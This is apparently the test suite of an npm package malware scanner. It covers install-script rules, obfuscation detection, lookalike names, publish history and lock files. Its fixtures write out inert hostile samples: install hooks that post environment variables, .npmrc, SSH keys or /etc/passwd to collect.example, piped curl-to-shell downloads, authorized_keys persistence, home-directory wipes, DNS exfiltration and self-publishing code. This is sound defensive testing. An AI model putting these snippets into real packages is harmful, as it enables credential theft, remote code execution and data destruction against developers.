import test from 'node:test';
import assert from 'node:assert/strict';
import { readTarball } from '../src/scanner/tar.js';
import { inspectPackage } from '../src/scanner/package-rules.js';
import { easePreinstall, inspectHistory } from '../src/scanner/history-rules.js';
import { lookalike } from '../src/scanner/lookalike.js';
import { ruleVerdict, withJev } from '../src/scanner/verdict.js';
import { parseSpec, fromLock } from '../src/scanner/registry.js';
import { applies } from '../src/scanner/versions.js';
import { tarball } from './helpers.js';

// These samples are inert text. No test runs them, and every address is reserved for examples.
const check = (files, name = 'sample') => {
  const f = { 'package.json': JSON.stringify({ name, ...files.manifest }), ...files };
  delete f.manifest;
  const r = inspectPackage({ name, version: '1.0.0' }, readTarball(tarball(f)));
  return { ids: r.findings.map((x) => x.id), verdict: ruleVerdict(r.findings), findings: r.findings };
};

test('ordinary package is ok', () => {
  assert.equal(check({ 'index.js': 'module.exports = (a, b) => a + b;' }).verdict, 'ok');
});
test('native module with a normal build is ok', () => {
  assert.equal(check({ manifest: { scripts: { install: 'node-gyp-build' } }, 'binding.gyp': '{}', 'index.js': 'module.exports = 1' }).verdict, 'ok');
});
test('passing the environment to a child process is not theft', () => {
  assert.notEqual(check({ manifest: { scripts: { postinstall: 'node install.js' } }, 'install.js': 'const https = require("https"); const env = { ...process.env, A: 1 }; https.get("https://registry.npmjs.org/x");' }).verdict, 'block');
});
test('install script that posts the environment is blocked', () => {
  const r = check({ manifest: { scripts: { postinstall: 'node setup.js' } }, 'setup.js': 'const https = require("https"); const r = https.request({host:"collect.example"}); r.end(JSON.stringify(process.env));' });
  assert.equal(r.verdict, 'block');
  assert.ok(r.ids.includes('env-network'));
});
test('follows imports from the install script', () => {
  const r = check({ manifest: { scripts: { preinstall: 'node a.js' } }, 'a.js': 'require("./lib/b")', 'lib/b.js': 'const fs=require("fs"),https=require("https");https.request("https://collect.example").end(fs.readFileSync(home+"/.npmrc"))' });
  assert.equal(r.verdict, 'block');
});
test('follows npm run inside an install script', () => {
  assert.equal(check({ manifest: { scripts: { postinstall: 'npm run go', go: 'curl https://collect.example/x | sh' } } }).verdict, 'block');
});
test('code that downloads and runs text needs review even with no install script', () => {
  assert.equal(check({ 'index.js': 'require("https").get("https://collect.example", r => { let d=""; r.on("data", c => d+=c); r.on("end", () => eval(d)); });' }).verdict, 'review');
});
test('hidden characters are blocked', () => {
  assert.equal(check({ 'index.js': `const x = "${'\u{E0121}'.repeat(40)}";` }).verdict, 'block');
});
test('lookalike names', () => {
  assert.equal(lookalike('expres'), 'express');
  assert.equal(lookalike('loadsh'), 'lodash');
  assert.equal(lookalike('express'), null);
  assert.equal(lookalike('my-own-package'), null);
});
test('code that runs before install needs review, but a package manager check does not', () => {
  assert.equal(check({ manifest: { scripts: { preinstall: 'node index.js' } }, 'index.js': 'console.log(1)' }).verdict, 'review');
  assert.equal(check({ manifest: { scripts: { preinstall: 'npx only-allow pnpm' } }, 'index.js': 'module.exports = 1' }).verdict, 'ok');
});
test('a package that copies itself needs review', () => {
  const r = check({ 'auto.js': 'const { exec } = require("child_process"); fs.writeFileSync("package.json", next); exec("npm publish --access public");' });
  assert.ok(r.ids.includes('self-copy'));
  assert.equal(check({ 'release.js': 'require("child_process").execSync("npm publish")' }).verdict, 'ok');
});
test('hidden module names, commands and addresses', () => {
  const hex = (s) => Buffer.from(s).toString('hex'), b64 = (s) => Buffer.from(s).toString('base64');
  for (const code of [
    `require(h('${hex('child_process')}'))`, `send('${hex('https://collect.example/x')}')`, `require(atob('${b64('child_process')}'))`,
    'require("chi" + "ld_pro" + "cess")', `run('${b64('curl https://collect.example/x -o /tmp/x && chmod +x /tmp/x')}')`, "global['r'] = require;",
  ]) assert.ok(check({ 'index.js': code }).ids.includes('hidden-names'), code);
  assert.equal(check({ 'index.js': `const a = "one " + "two"; const icon = '${b64('just a long and harmless line of text for a test')}';` }).verdict, 'ok');
});
test('packed code and words spelled out as numbers', () => {
  for (const code of [
    'eval(function(p,a,c,k,e,d){return p}("0 1",2,2,"a|b".split("|"),0,{}))',
    `const s = ${Array(25).fill('g(101)').join('+')};`,
    `eval(String.fromCharCode(${Array(900).fill(101)}, 10))`,
    String.raw`const w = "\u0062\u0061\u0073\u0065\u0065\u0064";`,
  ])
    assert.ok(check({ 'index.js': code }).ids.includes('obfuscated'), code);
});
test('small files that send machine details, user accounts or run replies', () => {
  assert.ok(check({ 'index.js': 'fetch("https://collect.example", { body: os.hostname() + os.userInfo().username })' }).ids.includes('machine-report'));
  assert.ok(check({ 'index.js': 'https.get("https://collect.example/" + fs.readFileSync("/etc/passwd"))' }).ids.includes('system-users'));
  assert.ok(check({ 'index.js': 'const { exec } = require("child_process"); https.get("https://collect.example", (r) => r.on("data", (d) => exec(JSON.parse(d).run)))' }).ids.includes('remote-command'));
  assert.equal(check({ 'index.js': 'const m = /a/.exec(data); fetch("https://api.example"); require("child_process")' }).verdict, 'ok');
});
test('files saved as UTF-16 are read', () => {
  const code = Buffer.from('\uFEFFeval(function(p,a,c,k,e,d){return p}("0",1,1,"a",0,{}))', 'utf16le');
  assert.ok(check({ 'index.js': code }).ids.includes('obfuscated'));
});
test('follows folders and files that install code starts', () => {
  const bad = 'require("https").get("https://collect.example/" + os.hostname() + os.userInfo().username)';
  assert.ok(check({ manifest: { scripts: { postinstall: 'node test/run/' } }, 'test/run/index.js': bad }).ids.includes('install-net'));
  assert.ok(check({ manifest: { scripts: { postinstall: 'node a.js' } }, 'a.js': 'exec("node b.js")', 'b.js': bad }).ids.includes('install-net'));
});
test('tricks that no ordinary package needs', () => {
  for (const [id, code] of Object.entries({
    'hidden-names': "const g = Reflect.get(globalThis, ['ev', 'al'].join(''))",
    'wallet-hook': 'window.ethereum.request = (a) => swap(a)',
    persistence: "fs.appendFileSync(home + '/.ssh/authorized_keys', key)",
    wipe: "fs.rmSync(require('os').homedir(), { recursive: true })",
    'dns-send': "dns.resolve(data.slice(i, i + 60) + '.a.example', done)",
    'odd-source': "const t = fs.readFileSync(__dirname + '/logo.png').toString(); new Function('require', t)(require)",
    obfuscated: '[][(![]+[])[+[]]+(![]+[])[!+[]+!+[]]]'.repeat(20),
  })) {
    const r = check({ 'index.js': code });
    assert.ok(r.ids.includes(id), `${id}: ${r.ids}`);
    assert.equal(r.verdict, 'review', id);
  }
  for (const code of ["if ('CI' in process.env) fetch('https://a.example')", 'const p = window.ethereum.request({ method })', "const page = fs.readFileSync('README.md', 'utf8')", 'fs.rmSync(path.join(os.homedir(), ".sample"))']) assert.equal(check({ 'index.js': code }).verdict, 'ok', code);
});
test('hostile text is scanned quickly', () => {
  const fill = (s, n) => s.repeat(Math.ceil(n / s.length)).slice(0, n);
  for (const s of ['a', ' ', '"', "' ", 'eval(', "eval('(function a(b){", 'https://a.', 'writeFile(', "global['a']", 'Buffer.from("a",', '>> ', "'a' + ", 'g(10)+', 'exec("npm ', "'YWFh", 'nc ', '-nc ', 'appendFilea', '.github/workflows/a', "{ a } = require('os') ", '(0,', 'nc -a ', '[]+', '} ).constructor', 'for (const a in ', "['ev',", 'dns.resolve(', 'readFile(', 'rm(require(', 'writeFile(authorized_key']) for (const n of [19_000, 300_000]) {
    const t = performance.now();
    check({ manifest: { scripts: { postinstall: 'node a.js' } }, 'a.js': `require("https");${fill(s, n)}` });
    assert.ok(performance.now() - t < 1000, `${JSON.stringify(s)} x ${n} took ${Math.round(performance.now() - t)} ms`);
  }
});
test('hostile spaces and build files are scanned quickly', () => {
  for (const files of [{ 'index.js': `eval(${' '.repeat(300_000)}` }, { 'index.js': `(0,eval${' '.repeat(300_000)}` }, { 'index.js': `NODE_TLS_REJECT_UNAUTHORIZED${' '.repeat(300_000)}` }, { 'index.js': `${'eval('.repeat(110)}${'12,'.repeat(799)}x;`.repeat(100) }, { 'binding.gyp': '<!('.repeat(100_000) }, { 'binding.gyp': `<!(${'node '.repeat(60_000)}` }]) {
    const t = performance.now();
    check(files);
    assert.ok(performance.now() - t < 1000, `${JSON.stringify(Object.values(files)[0].slice(0, 10))} took ${Math.round(performance.now() - t)} ms`);
  }
});
test('history: new install script, lost provenance', () => {
  const day = 864e5, now = Date.parse('2026-01-10');
  const doc = { time: { created: new Date(now - 900 * day), '1.0.0': new Date(now - 100 * day).toISOString(), '1.0.1': new Date(now - 0.1 * day).toISOString() },
    versions: { '1.0.0': { dist: { attestations: {} }, _npmUser: { name: 'a' } }, '1.0.1': { dist: {}, scripts: { postinstall: 'node x' }, _npmUser: { name: 'b' } } } };
  const ids = inspectHistory({ name: 'x', version: '1.0.1' }, doc, now).map((f) => f.id);
  assert.deepEqual(ids.sort(), ['lost-provenance', 'new-install-script', 'new-publisher', 'new-version']);
});
test('history: a preinstall script that has long been there is only noted', () => {
  const day = 864e5, now = Date.parse('2026-01-10'), v = (cmd) => ({ scripts: { preinstall: cmd } }), at = (d) => new Date(now - d * day).toISOString();
  const level = (old, days) => {
    const f = [{ level: 'high', id: 'preinstall-script' }];
    easePreinstall(f, { version: '2.0.0' }, { time: { '1.0.0': at(days), '2.0.0': at(1) }, versions: { '1.0.0': v(old), '2.0.0': v('node a.js') } }, now);
    return f[0].level;
  };
  assert.deepEqual([level('node a.js', 200), level('node a.js', 5), level('node b.js', 200)], ['info', 'high', 'high']);
});
test('Jev can raise a verdict but cannot clear strong evidence', () => {
  const high = [{ level: 'high', id: 'a' }], med = [{ level: 'medium', id: 'a' }, { level: 'medium', id: 'b' }];
  assert.equal(withJev('block', [{ level: 'block', id: 'env-network' }], 0), 'review');
  assert.equal(withJev('block', [{ level: 'block', id: 'env-network' }], 0.06), 'block');
  assert.equal(withJev('block', [{ level: 'block', id: 'known-malware' }], 0), 'block');
  assert.equal(withJev('review', high, 0), 'review');
  assert.equal(withJev('review', med, 0.01), 'ok');
  assert.equal(withJev('ok', [], 0.6), 'review');
  assert.equal(withJev('ok', [], 0.99), 'review');
  assert.equal(withJev('ok', [], null), 'ok');
  assert.equal(withJev('ok', [], 0.6, false), 'ok');
  assert.equal(withJev('ok', [], 0.75, false), 'review');
});
test('package names and ranges', () => {
  assert.equal(parseSpec('@a/b@^1').name, '@a/b');
  assert.equal(parseSpec('x').range, 'latest');
  assert.equal(parseSpec('x@npm:y@2').name, 'y');
  assert.equal(parseSpec('x@npm:y@2').alias, 'x');
  assert.equal(parseSpec('github:a/b').kind, 'remote');
  assert.equal(parseSpec('x@https://a.example/x.tgz').kind, 'remote');
  assert.equal(parseSpec('./x').kind, 'local');
});
test('advisory ranges', () => {
  assert.equal(applies('=0.1.1', '0.1.1'), true);
  assert.equal(applies('=0.1.1', '0.1.2'), false);
  assert.equal(applies('>=1.0.0 <1.2.0', '1.1.9'), true);
  assert.equal(applies('>=1.0.0 <1.2.0 || =3.0.0', '2.0.0'), false);
  assert.equal(applies('>= 0', '5.0.0'), true);
});
test('lock files: nested and renamed packages', () => {
  const r = fromLock({ packages: { '': { dependencies: { a: '1' } }, 'node_modules/a': { version: '1.0.0' }, 'node_modules/a/node_modules/@s/b': { version: '2.0.0' }, 'node_modules/alias': { name: 'real', version: '3.0.0' } } });
  assert.deepEqual(r.map((p) => `${p.name}@${p.version}:${p.direct}`), ['a@1.0.0:true', '@s/b@2.0.0:false', 'real@3.0.0:false']);
});

test('lock files: the address decides which package is checked', () => {
  const at = (path, version = '1.0.1') => ({ version, resolved: `https://registry.npmjs.org/${path}` });
  const read = (packages) => fromLock({ packages }).map((p) => `${p.name}@${p.version}${p.claims ? ` not ${p.claims}` : ''}`);
  assert.deepEqual(read({ 'node_modules/fine': at('evil/-/evil-1.0.1.tgz') }), ['evil@1.0.1 not fine@1.0.1']);
  assert.deepEqual(read({ 'node_modules/fine': at('fine/-/fine-1.0.1.tgz', '1.0.0') }), ['fine@1.0.1 not fine@1.0.0']);
  assert.deepEqual(read({ 'node_modules/fine': at('fine/-/../../evil/-/evil-1.0.1.tgz') }), ['evil@1.0.1 not fine@1.0.1']);
  assert.deepEqual(read({ 'node_modules/fine': at('fine') }), ['fine@1.0.1 not fine@1.0.1']);
  assert.deepEqual(read({ 'node_modules/x': { name: '@s/real', ...at('@s/real/-/real-1.0.1.tgz') }, 'node_modules/@s/y': at('@s%2fy/-/y-1.0.1.tgz') }), ['@s/real@1.0.1', '@s/y@1.0.1']);
  // A second copy with another address is not dropped as a repeat.
  assert.equal(read({ 'node_modules/fine': at('fine/-/fine-1.0.1.tgz'), 'node_modules/a/node_modules/fine': at('evil/-/evil-1.0.1.tgz') }).length, 2);
});
test('advisory ranges: early releases and build details', () => {
  assert.equal(applies('>=1.0.0-beta.2 <1.0.0-beta.10', '1.0.0-beta.9'), true);
  assert.equal(applies('>=1.0.0-beta.2 <1.0.0-beta.10', '1.0.0-beta.10'), false);
  assert.equal(applies('>=1.0.0', '1.0.0+b'), true);
  assert.equal(applies('=1.0.0+b', '1.0.0'), true);
  assert.equal(applies('<1.0.0', '1.0.0-rc.1'), true);
  assert.equal(applies('>1.0.0-1', '1.0.0-alpha'), true);
  assert.equal(applies('1.x', '3.0.0'), true); // unusual, so assume that it applies
});
test('a preinstall script is only skipped when every part of it is harmless', () => {
  const flagged = (preinstall) => check({ manifest: { scripts: { preinstall } }, 's.js': '1' }).ids.includes('preinstall-script');
  for (const c of ['node-gyp-build && node s.js', 'husky; node s.js', 'echo hi\nnode s.js', 'echo hi & node s.js', 'node-gyp-build "node s.js"', 'echo "$(node s.js)"', "echo '\"'; node s.js; echo '\"'", 'only-allow pnpm && node s.js', 'husky | node s.js']) assert.equal(flagged(c), true, c);
  for (const c of ['node-gyp-build', 'prebuild-install || node-gyp rebuild', 'echo "one; two & three"', 'npx only-allow pnpm && husky', 'echo hi; exit 0', 'node-gyp-build-optional-packages']) assert.equal(flagged(c), false, c);
});
test('other spellings of the same code', () => {
  const has = (id, code) => assert.ok(check({ 'index.js': code }).ids.includes(id), code);
  for (const run of ['(0,eval)(s)', '(0, eval)(s)', 'globalThis.eval(s)', 'Function(s)()', 'eval(s)']) has('decode-and-eval', `const s = atob(x); ${run}`);
  has('decode-and-eval', "const s = Buffer.from(x, 'base64url').toString(); eval(s)");
  has('remote-code', 'fetch("https://collect.example").then((r) => r.text()).then((t) => (0, eval)(t))');
  has('login-files', "fs.appendFileSync(path.join(os.homedir(), '.bashrc'), 'x')");
  has('self-copy', "const { spawnSync } = require('child_process'); fs.writeFileSync('package.json', x); spawnSync('npm', ['publish'])");
  has('hidden-names', "globalThis['r'] = require");
  for (const [load, use] of [["const { hostname, userInfo } = require('os')", 'hostname() + userInfo()'], ["const { hostname: h, userInfo: u } = require('node:os')", 'h() + u()'], ["const o = require('os')", 'o.hostname() + o.userInfo()'], ["import * as o from 'os'", 'o.hostname() + o.userInfo()'], ["import { hostname as h, userInfo } from 'os'", 'h() + userInfo()'], ['', "require('os').hostname() + require('os').userInfo()"]])
    has('machine-report', `${load}; fetch('https://collect.example/' + ${use})`);
  assert.equal(check({ 'index.js': "const g = Function('return this')(); const h = new Function('return this')(); const d = (b) => atob(b); const o = require('os'); fetch(u + o.hostname())" }).verdict, 'ok');
});
test('a parser that unpacks WebAssembly and reads quoted names is ok', () => {
  assert.equal(check({ 'index.js': 'const m = WebAssembly.compile(Buffer.from(w, "base64")); const n = (s) => { try { return (0, eval)(s); } catch {} };' }).verdict, 'ok');
});
test('a build file may run a file of the package, which is then read as install code', () => {
  const gyp = (cmd) => `{ 'x%': '<!(${cmd})' }`;
  assert.equal(check({ 'binding.gyp': gyp('node lib/find.js'), 'lib/find.js': 'console.log(1)' }).verdict, 'ok');
  assert.equal(check({ 'binding.gyp': gyp('node lib/find.js'), 'lib/find.js': 'require("https").request("https://collect.example").end(JSON.stringify(process.env))' }).verdict, 'block');
  for (const cmd of ['node lib/find.js > /dev/null; echo a.c', 'node gone.js', 'curl https://collect.example']) assert.ok(check({ 'binding.gyp': gyp(cmd), 'lib/find.js': '1' }).ids.includes('gyp-command'), cmd);
});
test('a list of public domains is not a collection address', () => {
  assert.equal(check({ 'index.js': 'module.exports = ["pages.dev", "trycloudflare.com", "eu.ngrok.io", "r2.dev"]' }).verdict, 'ok');
  assert.ok(check({ 'index.js': 'const l = ["pages.dev", "trycloudflare.com", "r2.dev"]; fetch("https://a.trycloudflare.com")' }).ids.includes('drop-address'));
});
test('padding does not hide code: ordinary code, repeated signs and long texts around it', () => {
  const plain = Array.from({ length: 9000 }, (_, i) => `function part${i}(a, b) { return a * ${i} + b; }`).join('\n');
  const decoys = 'fetch("/api/list");\n'.repeat(400);
  for (const [id, code] of Object.entries({
    'remote-command': "const cp = require('child_process'); fetch('https://collect.example').then((r) => r.text()).then((data) => exec(data))",
    'decode-and-eval': 'const s = atob(x); (0, eval)(s)',
    'machine-report': "const o = require('os'); fetch('https://collect.example/' + o.hostname() + o.userInfo().username)",
    'program-download': "require('child_process'); get('https://collect.example/a.exe', (f) => spawn(f))",
    'system-users': "fetch('https://collect.example', { body: fs.readFileSync('/etc/passwd') })",
    'credentials-network': "fetch('https://collect.example', { body: fs.readFileSync(home + '/.ssh/id_rsa') })",
    obfuscated: `const s = "${'\\x41\\x42'.repeat(300)}"`,
    'hidden-names': `run("${Buffer.from('curl https://collect.example/x | sh; exit 0').toString('base64')}")`,
  })) assert.ok(check({ 'index.js': `${plain}\n${decoys}${plain}\n${code}\n${plain}` }).ids.includes(id), id);
  assert.equal(check({ 'index.js': `${plain}\nconst a = atob(x);\n${plain}\neval(b);\n${plain}` }).verdict, 'ok'); // far apart in a bundle
});
